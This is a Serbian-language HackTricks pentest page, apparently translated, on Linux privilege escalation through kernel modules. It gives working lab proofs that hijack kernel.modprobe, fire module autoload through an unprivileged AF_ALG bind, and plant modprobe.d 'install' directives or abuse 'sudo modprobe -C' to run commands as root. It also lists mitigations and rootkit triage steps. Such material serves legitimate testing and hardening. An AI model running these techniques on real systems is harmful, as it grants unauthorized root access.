# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Zloupotreba modula kernela i komande modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Pogrešna podešavanja modula kernela i njihovog učitavanja

Podrška za module kernela predstavlja oblast visokog uticaja tokom provere eskalacije privilegija u Linuxu. Nemojte svaku poruku o nepotpisanom modulu smatrati dokazom mogućnosti zloupotrebe, već je iskoristite da odgovorite na praktična pitanja.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Može li trenutni korisnik da učitava module preko `sudo`, mogućnosti ili putanje do pomoćnog programa sa dozvolom za upis?
- Da li je učitavanje modula i dalje omogućeno?
- Da li je provera potpisa modula onemogućena?
- Da li je moguće upisivati u direktorijume modula, datoteke modula ili konfiguracione putanje `modprobe.d`?<sup>[[16]](#references)</sup>
- Da li je moguće čitati evidenciju kernela kako bi se potvrdilo šta se dogodilo?

Brza početna provera obuhvata sledeće provere statusa modula, potpisa, evidencije i stabla modula.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- Vrednost `modules_disabled=1` znači da se moduli ne mogu ni učitavati ni uklanjati, a vrednost se ne može vratiti na `0` pre ponovnog pokretanja.<sup>[[1]](#references)</sup>
- Vrednost `module.sig_enforce=1` u komandnoj liniji kernela ili `CONFIG_MODULE_SIG_FORCE=y` zahteva ispravno potpisane module; u suprotnom, nepotpisani moduli mogu biti učitani i označiti kernel kao kompromitovan.<sup>[[2]](#references)</sup>
- Vrednost `dmesg_restrict=0` ne ograničava pristup komandi `dmesg`; kada je vrednost `1`, pristup zahteva `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Putanje unutar `/lib/modules/$(uname -r)/` u koje je dozvoljeno upisivanje predstavljaju opasnost jer `modprobe` pretražuje to stablo i podatke o zavisnostima prilikom učitavanja modula.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Učitavanje modula i čitanje izlaza kernela

Ako imate opravdano odobrenje za učitavanje lokalnog modula, `insmod` umeće tačno onu datoteku `.ko` koju navedete. Funkcija init modula pokreće se kao deo učitavanja, a poruke zapisane pomoću `printk()` dospevaju u bafer evidencije kernela, koji se obično čita pomoću komande `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Minimalni postupak provere koristi `modinfo` za pregled metapodataka, `insmod` i `rmmod` za učitavanje i uklanjanje modula, `lsmod` za potvrdu da je modul učitan i `dmesg` za pregled evidencije kernela.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Ako `sudo -l` dozvoljava korišćenje komande `insmod`, `modprobe` ili omotača oko njih, smatrajte to kritičnim: `sudo -l` prikazuje privilegije korisnika koji je pokrenuo komandu, a za učitavanje modula kernela potreban je `CAP_SYS_MODULE`. Pogledajte odeljak [Mogućnosti Linuxa](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) za direktne načine zloupotrebe zasnovane na mogućnostima.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>Dozvola za `insmod` preko sudo

Pravilo za sudo koje korisniku dozvoljava pokretanje komande `insmod` nije uporedivo sa dozvolom za uobičajeni administrativni pomoćni program. Kod za inicijalizaciju modula pokreće se prilikom umetanja, pa je ključno pitanje za proveru da li taj korisnik može da izabere ili izmeni modul koji se učitava.<sup>[[3]](#references)</sup>

Sledeći uopšteni postupak provere ponavlja navedene provere pregleda, učitavanja, statusa, evidencije i uklanjanja za modul koji se razmatra.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Ako korisnik može da obezbedi proizvoljnu datoteku `.ko`, u okviru ovlašćene procene ovo pravilo treba smatrati potpunom kompromitacijom sistema. Bezbedniji operativni pristup je da se učitavanje modula ne delegira preko sudo; ako je to neizbežno, ograničite tačnu putanju, vlasništvo, dozvole, pravila potpisivanja i postupak uklanjanja.<sup>[[3]](#references)[[10]](#references)</sup>

За безазлен образац изградње модула у контролисаној лабораторији, испод су приказани минимални изворни код и Makefile; облик `make -C /lib/modules/$(uname -r)/build M=$PWD` прати документовани kbuild поступак за спољне модуле.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Изградњу и учитавање обављајте само у овлашћеној лабораторији; kbuild гради спољни модул, а команде за учитавање и уклањање позивају интерфејсе модула језгра.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Провере злоупотребе `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` означава помоћни кориснички програм који језгро покреће при захтевима за аутоматско учитавање модула; овај sysctl утиче на аутоматско учитавање, а не на експлицитно уметање модула. Ако нападач може да га промени тако да указује на извршну датотеку у коју може да уписује, па затим покрене захтев за модулом, тај помоћни програм постаје путања за извршавање кода са привилегијама. Постављањем празног низа онемогућавају се захтеви за аутоматско учитавање; ако је `CONFIG_STATIC_USERMODEHELPER=y`, непразна вредност се замењује путањом статичког помоћног програма уграђеног приликом компајлирања.<sup>[[1]](#references)</sup>

Проверите тренутну путању помоћног програма преко sysctl интерфејса језгра и прегледајте власништво и режим приступа циљној датотеци.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Проверите да ли се може утицати на sysctl, делегирана sudo правила или могућности датотеке.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Следећи образац намењен је искључиво лабораторијској употреби: мења путању помоћног програма и покреће документовани захтев за аутоматско учитавање модула; користите га само на изолованом, овлашћеном систему.<sup>[[1]](#references)</sup>

У савременим језгрима Linux-а немојте користити непознату извршну датотеку као универзални окидач: наслеђено аутоматско учитавање модула за прилагођене бинарне формате уклоњено је у Linux-у 6.14, док документација језгра наводи непознат тип система датотека као путању за захтев аутоматског учитавања модула.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

На ојачаним системима ово би требало да не успе ако дозволе спречавају непривилеговано уписивање у `kernel.modprobe`, ако путања помоћног програма није уписива или ако је аутоматско учитавање модула онемогућено.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Непривилеговани окидач за аутоматско учитавање преко AF_ALG

Горњи окидач система датотека користи привилеговану команду `mount`.<sup>[[1]](#references)</sup> Тамо где су доступни AF_ALG сокети, непривилеговани позивалац уместо тога може да веже један за намерно непостојећи тип.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` затим захтева `algif-<type>` преко `request_module()`, који позива подешени помоћни програм за модуле.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Ово и даље функционише и након уклањања наслеђеног аутоматског учитавања за непознате бинарне формате у Linux-у 6.14, аутоматско учитавање.<sup>[[11]](#references)[[17]](#references)</sup> Неуспешан `bind()` је очекиван јер тип не постоји; проверите споредни ефекат помоћног програма, а не повратну вредност сокета.<sup>[[17]](#references)[[18]](#references)</sup>

У овлашћеној лабораторији најпре подесите контролисани помоћни програм или правило `modprobe.d`, а затим покрените један захтев без `sudo` или `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ прихвата AF_ALG торку за везивање `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Ова путања захтева употребљив AF_ALG сокет и непразну вредност `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> На језгрима која имају `/proc/sys/crypto/af_alg_restrict`, вредност `2` онемогућава креирање AF_ALG сокета; вредност `1` ограничава алгоритме, али не спречава захтев за непостојећи тип у `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> LSM може да одбије захтев за модулом пре него што се позове помоћни програм.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Уписива конфигурација `modprobe.d` и `sudo modprobe -C`

Пре разрешавања модула, `modprobe` чита датотеке `.conf` из конфигурационих директоријума као што су `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` и `/lib/modprobe.d`, редом првенства. Датотека истог имена у директоријуму вишег приоритета засениће датотеку нижег приоритета. Још важније, директива `install <module> <command>` покреће произвољну команду љуске **уместо** уметања тог модула. Стога уписива путања до конфигурације може постати одложено извршавање команди са акредитивима каснијег привилегованог позиваоца `modprobe`; примена потписа модула језгра не потврђује аутентичност ове корисничке команде.<sup>[[16]](#references)</sup>

Проверите дозволе директоријума и датотека, а затим прегледајте ефективну конфигурацију. `modprobe -n -v` је безбедан за проверу резолуције јер режим пробног покретања не учитава модул нити извршава команду `install`/`remove`. Предност дајте команди `modprobe -c` уместо застарелог облика `--showconfig`, који је у актуелној документацији за kmod означен за уклањање након издања kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Неограничено sudo правило за `modprobe` може да се искористи чак и ако произвољне датотеке `.ko` не пролазе проверу потписа: `-C` бира директоријум конфигурације под контролом нападача, из којег процес покренут преко sudo-а може да изврши команду `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Ако је директоријум `modprobe.d` видљив помоћном програму језгра уписив, исти [окидач за аутоматско учитавање AF_ALG-а](#unprivileged-af_alg-autoload-trigger) може одмах да покрене директиву `install algif-htprobe`, без чекања да администратор позове `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> За овлашћено лабораторијско тестирање, ставите безопасну команду за означавање у уписиву датотеку `.conf`, проверите резолуцију помоћу `modprobe -n -v algif-htprobe`, а затим покрените горњи окидач.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` и провера потписа модула спречавају учитавање модула, али не и ову корисничку команду `install`; празан параметар `kernel.modprobe` или блокирана путања AF_ALG спречавају овај начин аутоматског учитавања.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Да бисте ублажили ризик, не додељујте преко sudo-а право на покретање `modprobe` без ограничења аргумената, уверите се да су сви директоријуми конфигурације у власништву root-а и да нису уписиви, и проверите неочекиване директиве `install`/`remove`. Када поуздан административни поступак мора да заобиђе такве директиве за један модул, `modprobe --ignore-install` их игнорише за тај именовани модул, али зависности и даље могу имати сопствене команде.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Провера уписивости директоријума `/lib/modules`

Уписиви директоријуми модула могу омогућити замену модула, постављање злонамерних модула или злоупотребу аутоматског учитавања, у зависности од тога како се касније позива `modprobe`; `modprobe` претражује `/lib/modules/$(uname -r)` и користи податке о зависностима приликом разрешавања модула.<sup>[[8]](#references)</sup>

Проверите уписиве датотеке модула и метаподатке зависности/алијаса у стаблу модула активног издања језгра.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Ако пронађете уписив садржај модула, проверите како `modprobe` разрешава зависности и како `modinfo` приказује метаподатке модула.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Безбедносне напомене:

- Нека директоријум `/lib/modules` буде у власништву `root:root` и неуписив за кориснике.<sup>[[8]](#references)</sup>
- Поставите `kernel.modules_disabled=1` након покретања система, кад год је то оперативно могуће.<sup>[[1]](#references)</sup>
- На системима којима су потребни модули који се могу учитати, захтевајте потписивање модула.<sup>[[2]](#references)</sup>
- Надгледајте уписивање у `/proc/sys/kernel/modprobe`, `/lib/modules` и директоријуме конфигурације `modprobe.d`, као и неочекивано покретање команди `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Тријажа руткита заснованих на модулима

Злонамерни модул може да пресреће системске позиве, VFS или приказе у `/proc`, мрежне путање или провере акредитива како би сакрио процесе и датотеке, преусмерио саобраћај или пресрео тајне. Такође може да се уклони са списка модула који приказује `lsmod`. Постојаност се може остварити помоћу алијаса или правила за инсталацију у `modprobe.d`, директоријума `/etc/modules-load.d`, системске јединице systemd, садржаја initramfs-а или заменом легитимне датотеке `.ko`. Уобичајен резултат команде `lsmod` представља користан доказ, али компромитација на нивоу језгра може учинити спискове које језгро пружа непоузданим. Упоредите учитане модуле, датотеке на диску, конфигурацију покретања, евиденције учитавања модула и поуздану спољну телеметрију.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Проверите неочекивана имена модула, путање, зависности, потписе и времена учитавања. Поруке о означавању језгра као компромитованог и о непотписаним модулима могу бити трагови, али нису доказ постојања руткита. Ако се сумња на руткит, прикупите доказе из поуздане слике система или окружења за опоравак пре него што се ослоните на излаз активног језгра. На страници [процене рањивости језгра](kernel-vulnerability-assessment.md) обрађују се конфигурација и изложеност дијагностичких података, укључујући tracefs и прикачене BPF објекте.



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Документација за /proc/sys/kernel/ — документација језгра Линукса](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Механизам за потписивање модула језгра — документација језгра Линукса](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — приручник за Линукс](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Основе управљачких програма — документација језгра Линукса](https://docs.kernel.org/driver-api/basics.html)
- [6] [Евидентирање порука помоћу printk — документација језгра Линукса](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Изградња спољних модула — документација језгра Линукса](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — приручник за Линукс](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Спојање ознаке „execve-v6.14-rc1“ — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — приручник за Линукс](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — приручник за Линукс](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Оживљавање технике modprobe_path: заобилажење закрпе search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALG везивање и захтев за модул — изворни код језгра Линукса](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Позивање помоћног програма за модуле — изворни код језгра Линукса](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — документација за Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — документација за Linux kernel](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
